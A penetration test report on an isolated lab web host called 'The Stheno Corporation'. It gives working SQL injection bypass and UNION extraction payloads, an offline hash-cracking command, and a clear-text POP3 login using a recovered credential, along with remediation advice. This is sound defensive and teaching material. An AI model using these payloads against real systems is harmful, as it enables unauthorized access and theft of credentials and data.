

# Vulnerability Assessment & Penetration Test Report
**Target:** "The Stheno Corporation" Web Application & Host (192.168.56.105)
**Date:** 25 December 2026

## 1. Executive Summary
This report documents a vulnerability assessment and penetration test against a single host (192.168.56.105) hosting a custom web application for "The Stheno Corporation," a phpMyAdmin instance, SSH, and a POP3 mail service, inside an isolated lab network.

The assessment found a **critical, unauthenticated SQL injection** vulnerability in the application's login and account-search functionality. This allowed authentication bypass outright, and was further exploited via UNION-based injection to enumerate the database schema and extract the full `users` table, including password hashes. One hash was cracked offline in under a second using a common wordlist. That credential was rejected by SSH but worked against POP3, giving mailbox access that exposed internal correspondence — including a physical door code and a reference to proprietary source code ("the Main Controller") being sent as an email attachment.

Together, these findings represent a full compromise path from anonymous network access to internal data and credential disclosure — in production this would be a severe breach of both digital and physical security.

**Key stats:** 1 host, 4 open ports (22/80/110/30109) · 2 SQL injection points · 8 hashes extracted, 1 cracked in ~1s · 8 mailbox messages read in clear text · **Overall risk: Critical**

## 2. Scope & Engagement Details
| Item | Detail |
|---|---|
| Target | 192.168.56.105 ("The Stheno Corporation" web app) |
| Network | 192.168.56.0/24 (isolated VirtualBox host-only lab) |
| Assessment type | Black-box vulnerability assessment & penetration test |
| Attacker host | Kali Linux (192.168.56.103) |
| Tools used | ARP scanning, nmap, curl, Hashcat, John the Ripper, nc, ssh |

## 3. Methodology
Host/service discovery → service fingerprinting → web app enumeration → SQL injection identification and exploitation → offline hash cracking → credential-reuse testing across services → mailbox review for sensitive data exposure. No destructive actions were taken.

## 4. Findings Summary
| ID | Finding | Severity |
|---|---|---|
| F1 | SQL Injection – Authentication Bypass & Data Extraction | **Critical** |
| F2 | Weak / Reused Credentials (cracked offline) | **High** |
| F3 | Unencrypted POP3 exposes credentials & data in transit | **High** |
| F4 | Outdated / EOL phpMyAdmin exposed | **High** |
| F5 | Sensitive info disclosure via internal email (IP & physical security) | Medium |
| F6 | Unidentified service on 30109/tcp | Low |
| F7 | Verbose service banners aid recon | Info |

## 5. Detailed Findings

### F1 — SQL Injection: Authentication Bypass & Data Extraction [Critical]
`/login/index.php` and its account-search feature (`qUser` parameter) build SQL by directly concatenating user input.

Auth bypass:
```
curl -s -c cookies.txt -X POST http://192.168.56.105/login/index.php \
  -d "username=admin' OR '1'='1&password=x&LoginUser=Submit"
```
Column count confirmed via ORDER BY (1 succeeds, 2+ errors → 1 column), then escalated:
```
UNION SELECT CONCAT(database(),0x3a,version())--
UNION SELECT GROUP_CONCAT(table_name SEPARATOR 0x2c) FROM information_schema.tables WHERE table_schema=database()--
UNION SELECT GROUP_CONCAT(column_name SEPARATOR 0x2c) FROM information_schema.columns WHERE table_name=0x7573657273--
UNION SELECT GROUP_CONCAT(username,0x3a,password,0x3a,accountType SEPARATOR 0x0a) FROM users--
```
**Impact:** full auth bypass and/or complete database extraction by an unauthenticated attacker.

### F2 — Weak / Reused Credentials [High]
8 hashes extracted → cracked offline:
```
john --format=raw-md5 --wordlist=rockyou.txt hashes.txt
→ dexter (robert)   1g 0:00:00:01 DONE
```
One of eight cracked in ~1 second — unsalted MD5, trivially guessable password.
**Impact:** rapid credential recovery from any DB dump; broken hashing scheme.

### F3 — Unencrypted POP3 Exposes Credentials & Data [High]
No STLS/POP3S observed. Credential worked in clear text:
```
nc 192.168.56.105 110
USER robert
PASS dexter
+OK Messaging Service Open, 8 messages
```
All 8 messages (plus an attachment) retrieved unencrypted.
**Impact:** credential reuse + clear-text transport turns one cracked hash into full mailbox compromise, and exposes the same data to passive eavesdropping.

### F4 — Outdated / EOL phpMyAdmin [High]
Exposed at `/phpmyadmin/`, version 4.6.6deb4 — years past end-of-life with multiple public CVEs (XSS, info disclosure, in some builds auth bypass/LFI).
**Impact:** increased attack surface; potential direct DB access if credentials are obtained.

### F5 — Sensitive Info Disclosure via Email [Medium]
Mailbox contained:
- A spoofable/NULL-sender message: "report to level 34 effective immediately"
- Reference to proprietary source code ("the Main Controller") being destroyed company-wide, with a copy exfiltrated as an email attachment
- A physical door code sent in clear text: **7589**
- Casual discussion of an in-person meeting (useful for physical social engineering)

Attachment retrieved directly via:
```
curl -v "pop3://192.168.56.105/5" --user robert:dexter -o msg5_raw.txt
```
**Impact:** exposes both intellectual property and physical access controls.

### F6 — Unidentified Service, 30109/tcp [Low]
```
sudo nmap -p- -T4 192.168.56.105 -oN nmap-allports.txt
30109/tcp open  unknown
```
Not fingerprinted during this engagement — unknown risk, needs follow-up triage.

### F7 — Verbose Service Banners [Info]
`nmap -sC -sV -A` returned SSH (OpenSSH 7.9p1 Debian 10+deb10u1), HTTP (Apache 2.4.38 Debian, title "The Stheno Corporation"), and SSH host key fingerprints — aided recon but not independently exploitable.

| Port | State | Service | Notes |
|---|---|---|---|
| 22/tcp | open | ssh | OpenSSH 7.9p1 Debian |
| 80/tcp | open | http | Apache 2.4.38 (Debian) |
| 110/tcp | open | pop3 | Clear-text mail retrieval |
| 30109/tcp | open | unknown | Not fingerprinted |

## 6. Attack Chain Narrative
1. ARP scan discovered 192.168.56.105 on the lab network.
2. Full + targeted nmap scans enumerated SSH, HTTP, POP3, and the "Stheno Corporation" app.
3. Web enumeration found phpMyAdmin and the custom login portal.
4. SQL injection bypassed auth; a second injection point enabled full UNION-based DB extraction.
5. Extracted hashes cracked offline, recovering a valid credential for `robert`.
6. Credential reuse: SSH rejected it, POP3 accepted it.
7. Mailbox access disclosed a door code and a source-code exfiltration reference, plus the attachment itself.
8. A second candidate credential was subsequently tested against the application login, illustrating how mailbox content can feed further credential-stuffing attempts.

## 7. Risk Rating Methodology
- **Critical** — unauthenticated, trivially reproducible, full compromise.
- **High** — significant data/credential exposure, minimal further effort needed.
- **Medium** — meaningful sensitive-data exposure, limited direct exploitability.
- **Low** — limited direct impact, expands attack surface.
- **Info** — contextual, no standalone risk.

## 8. Recommendations
**Immediate:**
- Use parameterized queries everywhere; eliminate string-concatenated SQL.
- Rotate all credentials; move to salted, adaptive hashing (bcrypt/Argon2).
- Patch or restrict phpMyAdmin (IP allow-list/VPN + MFA), or remove it.
- Disable plain POP3; require POP3S/IMAPS or migrate mail platforms.
- Rotate the disclosed door code; review physical access processes.
- Stop sending source code/IP over unencrypted, unmonitored email.

**Follow-up:**
- Enforce unique credentials across all services.
- Add input validation and a WAF.
- Fingerprint and assess port 30109/tcp.
- Centralize logging/alerting for auth failures and anomalous queries.
- Re-test after remediation.

## 9. Appendix — Evidence Index
ARP/ICMP discovery · nmap full + detailed scans · phpMyAdmin version disclosure · SQLi auth-bypass and UNION extraction chain · hashcat/John cracking session · SSH attempt (rejected) + POP3 login/mailbox retrieval · full 8-message mailbox dump · raw POP3 attachment retrieval.

